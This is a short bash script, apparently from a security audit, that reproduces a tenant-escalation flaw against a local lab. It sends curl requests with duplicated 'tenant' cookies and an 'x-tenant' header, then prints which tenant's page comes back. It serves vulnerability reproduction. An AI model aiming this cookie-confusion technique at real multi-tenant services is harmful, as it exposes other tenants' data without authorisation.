#!/usr/bin/env bash
# Replays the Proxy-identity escalation against a lab built by audit/lab.sh.
# Usage: ./audit/repro/tenant-escalation.sh [port]
set -uo pipefail
PORT=${1:-3210}
BODY='grep -o <main>.*</main> | sed s/<!-- -->//g'
probe() {
  local cookie=$1 header=${2:-}
  local body
  if [ -n "$header" ]; then
    body=$(curl -s -H "Cookie: $cookie" -H "x-tenant: $header" "http://127.0.0.1:$PORT/tenant")
  else
    body=$(curl -s -H "Cookie: $cookie" "http://127.0.0.1:$PORT/tenant")
  fi
  printf 'Cookie: %-26s x-tenant: %-7s -> %s\n' "$cookie" "${header:-<none>}" \
    "$(echo "$body" | grep -o '<main>.*</main>' | sed 's/<!-- -->//g')"
}
probe "tenant=acme" "victim"
probe "tenant=evil; tenant=acme" "victim"
probe "tenant=acme; tenant=evil" "victim"
probe "tenant=evil; tenant=acme" ""
